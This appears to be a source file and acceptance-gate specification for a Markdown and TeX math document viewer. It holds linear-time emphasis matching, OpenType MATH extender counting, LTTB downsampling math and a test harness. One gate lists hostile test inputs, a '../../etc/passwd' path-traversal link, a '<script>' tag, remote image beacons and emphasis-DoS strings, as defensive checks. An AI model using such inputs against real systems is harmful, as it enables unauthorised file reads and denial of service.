pub fixed uint32:OT_TAG_MATH = 1296127048u32; // 'M','A','T','H' = 0x4D415448

// 1. CommonMark 0.31.2 §6.2 Linear-Time Emphasis Delimiter "Rule of 3" Matcher (eliminates regex backtracking DoS!).
// Returns `true` if `open_len` and `close_len` are ALLOWED to form an emphasis pair.
pub func:cmark_delims_can_match = bool(int64:open_len, int64:close_len, bool:open_can_close, bool:close_can_open) pure never fails {
    int64:ol = is (open_len < 1i64) : 1i64 : (is (open_len > 65536i64) : 65536i64 : open_len);
    int64:cl = is (close_len < 1i64) : 1i64 : (is (close_len > 65536i64) : 65536i64 : close_len);
    if ((!open_can_close) && (!close_can_open)) {
        pass true;
    }
    int64:sum_mod3 = (ol + cl) % 3i64;
    if (sum_mod3 != 0i64) {
        pass true;
    }
    // Both lengths individually multiples of 3 ARE allowed to match per CommonMark 0.31.2 §6.2!
    if (((ol % 3i64) == 0i64) && ((cl % 3i64) == 0i64)) {
        pass true;
    }
    pass false;
};

// 2. OpenType 1.9.1 `MATH` (`GlyphAssembly`) Extender Copy Count Solver (`Q26.6`, bounded `<= 256` copies).
// Given `target_q6`, `non_extender_max_span_q6` (at `minConnectorOverlap`), and `per_cycle_extender_gain_q6`,
// returns the exact number of extender cycles `0..256` required to cover `target_q6`.
pub func:ot_math_extender_cycles_q6 = int64(int64:target_q6, int64:base_max_span_q6, int64:cycle_gain_q6) pure never fails {
    if (target_q6 <= base_max_span_q6) { pass 0i64; }
    if (cycle_gain_q6 <= 0i64) { pass 0i64; }
    int64:t_clamped = is (target_q6 > 1048576i64) : 1048576i64 : target_q6;
    int64:b_clamped = is (base_max_span_q6 < 0i64) : 0i64 : (is (base_max_span_q6 > t_clamped) : t_clamped : base_max_span_q6);
    int64:g_clamped = is (cycle_gain_q6 > 1048576i64) : 1048576i64 : cycle_gain_q6;
    int64:deficit = t_clamped - b_clamped;
    int64:cycles = ((deficit + g_clamped) - 1i64) / g_clamped;
    pass (is (cycles > 256i64) : 256i64 : cycles);
};

// 3. Zero-Float LTTB (Largest-Triangle-Three-Buckets) Double-Triangle-Area Metric (`|ax(by - cy) + bx(cy - ay) + cx(ay - by)|`).
pub func:lttb_double_area_q6 = int64(int64:ax, int64:ay, int64:bx, int64:by, int64:cx, int64:cy) pure never fails {
    int64:x1 = is (ax < (0i64 - 16777216i64)) : (0i64 - 16777216i64) : (is (ax > 16777216i64) : 16777216i64 : ax);
    int64:y1 = is (ay < (0i64 - 16777216i64)) : (0i64 - 16777216i64) : (is (ay > 16777216i64) : 16777216i64 : ay);
    int64:x2 = is (bx < (0i64 - 16777216i64)) : (0i64 - 16777216i64) : (is (bx > 16777216i64) : 16777216i64 : bx);
    int64:y2 = is (by < (0i64 - 16777216i64)) : (0i64 - 16777216i64) : (is (by > 16777216i64) : 16777216i64 : by);
    int64:x3 = is (cx < (0i64 - 16777216i64)) : (0i64 - 16777216i64) : (is (cx > 16777216i64) : 16777216i64 : cx);
    int64:y3 = is (cy < (0i64 - 16777216i64)) : (0i64 - 16777216i64) : (is (cy > 16777216i64) : 16777216i64 : cy);

    int64:det = (x1 * (y2 - y3)) + (x2 * (y3 - y1)) + (x3 * (y1 - y2));
    pass (is (det < 0i64) : (0i64 - det) : det);
};

pub func:nikos_proof_harness = int32() never fails {
    // 1. CommonMark Rule of 3: interior `*` (1) + `**` (2) -> sum 3 (not both mult of 3) -> blocked! `***` (3) + `***` (3) -> allowed!
    if (raw cmark_delims_can_match(1i64, 2i64, false, true)) { pass 1i32; }
    if (!(raw cmark_delims_can_match(3i64, 3i64, true, true))) { pass 2i32; }

    // 2. Stretchy brace needing 80px (`5120 Q26.6`) with base parts `3000 Q26.6` and extender gain `640 Q26.6` -> `ceil(2120 / 640) = 4` cycles!
    if ((raw ot_math_extender_cycles_q6(5120i64, 3000i64, 640i64)) != 4i64) { pass 3i32; }
    if ((raw ot_math_extender_cycles_q6(2000i64, 3000i64, 640i64)) != 0i64) { pass 4i32; }

    // 3. LTTB right triangle `(0,0), (100,200), (200,0)` -> double area = `|100 * (0 - 0) + ...| = 40000`
    if ((raw lttb_double_area_q6(0i64, 0i64, 100i64, 200i64, 200i64, 0i64)) != 40000i64) { pass 5i32; }

    pass 0i32;
};

func:main = int32(cstring[]:argv) {
    if (argv.len < 0i64) { exit 2i32; }
    exit (raw nikos_proof_harness());
};

// Exit codes: nitpick-libs/PLAYBOOK.md section 3 (DriverLeak = 103 is this stack's own; the PLAYBOOK assigns none).
func:failsafe = int32(Error:e) {
    pick (e) {
        (OutOfBounds)       { exit 94i32; },
        (IntOverflow)       { exit 93i32; },
        (DivByZero)         { exit 97i32; },
        (DivOverflow)       { exit 98i32; },
        (ShiftRange)        { exit 115i32; },
        (LimitViolated)     { exit 109i32; },
        (DecreasesViolated) { exit 108i32; },
        (HeapOom)           { exit 92i32; },
        (HeapBadRequest)    { exit 91i32; },
        (StackExhausted)    { exit 106i32; },
        (MachineFault)      { exit 107i32; },
        (Unreachable)       { exit 95i32; },
        (WildLeak)          { exit 96i32; },
        (DriverLeak)        { exit 103i32; },
        (*)                 { exit 99i32; }
    }
    exit 9i32;
};
```

## 7. 22 Measurable Acceptance Gates (`AT-DOC-01..22`)

1. **`AT-DOC-01` (Strict Picky, Zero-WebView & Keyword Hygiene)**: `100%` of `src/` and `tests/` compile under `npkc --extra-picky=no-wildx` with `0` C/C++ dependencies and `0` `DEF-235` banned keywords.
2. **`AT-DOC-02` (CommonMark `0.31.2` + GFM AST Conformance)**: Passes `100%` of the CommonMark `0.31.2` non-raw-HTML block/inline spec examples plus GFM tables, task lists, strikethrough, footnotes, and `[!NOTE]..[!CAUTION]` alerts.
3. **`AT-DOC-03` (`O(N)` Linear-Time `RUSTSEC-2026-0433` & Emphasis DoS Immunity)**: Parsing `64 KiB` of adversarial `*a*a*..._`, unclosed `[[[[...`, and nested `![[![[...]]]]` input completes in **`< 3 ms`** with strictly linear $T(2N) / T(N) \le 2.15$ scaling.
4. **`AT-DOC-04` (Zero Remote Beacon & `openat2` Workspace Confinement)**: Opening an untrusted Markdown document with `![](https://...)`, `<script>`, or `![](../../etc/passwd)` performs **`0` network requests** and blocks all path traversal / symlink escapes outside the document root, including a symlink in a parent directory of the asset.
5. **`AT-DOC-05` (`< 0.4 ms` Incremental Live-Edit Re-Parse)**: Editing 1 paragraph inside a `10,000`-line Markdown file re-parses and re-lays-out only the modified block in `< 0.4 ms`.
6. **`AT-DOC-06` (`CVE-2021-42574` Trojan-Source Code-Block Defense)**: Fenced code blocks containing `U+202E` (`RLO`) or `U+2066..2069` isolates never reorder tokens across syntax boundaries (`HL4`) and render visible high-contrast `<RLO>` warning badges.
7. **`AT-DOC-07` (Bounded TeX Math Parser Total-Function Safety)**: Parses nested fractions, $n$-th roots, matrices, `\left..\right` delimiters, and big operators up to depth `64`; depth `> 64` or malformed braces recover cleanly as inline error pills with `0` panics.
8. **`AT-DOC-08` (OpenType 1.9.1 `MATH` `0x4D415448` Bounds-Checked Reader)**: Parses `Latin Modern Math`, `STIX Two Math`, and `Noto Sans Math` `MATH` tables cleanly and rejects truncated/OOB subtable offsets with `EDocInvalidMathTable`.
9. **`AT-DOC-09` (`Q26.6` Math Box Determinism & 4-Corner Kerning)**: `-O0` and `-O2` builds produce bit-identical `Q26.6` `MathBoxQ6` coordinates across nested integrals, 4-corner kerned $f_i^2$, `'ssty'` scripts, and `'dtls'` accented $\hat{\imath}$.
10. **`AT-DOC-10` (`GlyphAssembly` Extender Overlap & `800%` Vector Sharpness)**: Stretchy braces/integrals/radicals respect `minConnectorOverlap` (`0`-pixel gaps between assembled glyph parts) and render as crisp Slug GPU / `4xN` SIMD vector curves up to `800%` zoom.
11. **`AT-DOC-11` (Sugiyama Cycle-Breaking & Crossing Reduction)**: Cyclic `npkprove`/CFG graphs up to `2,000` nodes lay out deterministically with zero infinite loops and monotonic rank progression.
12. **`AT-DOC-12` (Brandes-Köpf `O(|V|+|E|)` Speed & 1-Click Proof Navigation)**: A `2,000`-node, `5,000`-edge `npkprove` obligation DAG lays out in **`< 8 ms`** (`-O2`) with balanced straight inner segments, and clicking any node emits `IdeOpenDiagnostic{ file, line, col }`.
13. **`AT-DOC-13` (`1,000,000`-Point `< 3 ms` `LTTB` + `M4` Zero-Missed-Spike Proof)**: Downsampling `1,000,000` samples to `1,920` columns completes in `< 3 ms`, and `M4` preserves a **single-sample `+100 dB` impulse spike** at its exact pixel column across all zoom levels.
14. **`AT-DOC-14` (Mixed RTL/LTR BiDi Prose + Inline Math + GFM Auto-Tables)**: Arabic/Hebrew/English paragraphs mixed with LTR `$E = mc^2$` formulas and multi-column GFM tables wrap and align without overlapping glyphs.
15. **`AT-DOC-15` (Synchronized `npksvg` Theme Slots & Inline `npkvideo` Replays)**: Switching `DocViewAnvil` between Light, Dark, and High-Contrast themes recolors embedded `npksvg` `currentColor` diagrams in `O(1)` and plays embedded `npkvideo` clips inline.
16. **`AT-DOC-16` (`120 Hz` Fenwick-Tree Virtualization on `50,000` Blocks)**: The 22 Nitpick blueprints, concatenated and repeated to `> 25,000` lines / `50,000` AST nodes, scroll at **`< 0.5 ms` CPU frame time** (`120 Hz`) with `< 24 MiB` resident layout memory.
17. **`AT-DOC-17` (Tri-Format Rich Clipboard Copy)**: Selecting across headings, tables, and `$$\int_0^1 x^2 dx$$` supports clean `Copy Plain Text`, `Copy Markdown`, and `Copy TeX` extraction.
18. **`AT-DOC-18` (Instant Fuzzy Heading Outline & Incremental Search)**: Outline jump and full-document incremental text search across `50,000` lines complete in `< 2 ms`.
19. **`AT-DOC-19` (`npkbus` AT-SPI2 Document, Table & Spoken-Math Accessibility)**: Linux `Orca` navigates document headings, table row/column headers, and spoken math trees (`"fraction numerator a plus b over denominator c"`) over `npkbus`.
20. **`AT-DOC-20` (Live `npkvulkan -> npkrender-fb` GPU Failover)**: Killing `npkvk_drv` while viewing a mixed Markdown + OpenType `MATH` + Proof-DAG + `1M`-point chart page transitions seamlessly to `npkrender-fb` on the next frame with `0` scroll jump or lost selection.
21. **`AT-DOC-21` (NIKOS Formal Verification Gate)**: `ikos-analyzer` reports **`0` errors and `0` warnings (`SAFE`)** across `npkdocview_seed.npk` (`70` checks) and all pure parser, `MATH`, Sugiyama-BK, and `LTTB`/`M4` modules.
22. **`AT-DOC-22` (Headless Linux CI Reproducibility)**: `scripts/run_headless_docview_ci.sh` passes end-to-end in a GPU-free Linux container in `< 45` seconds.
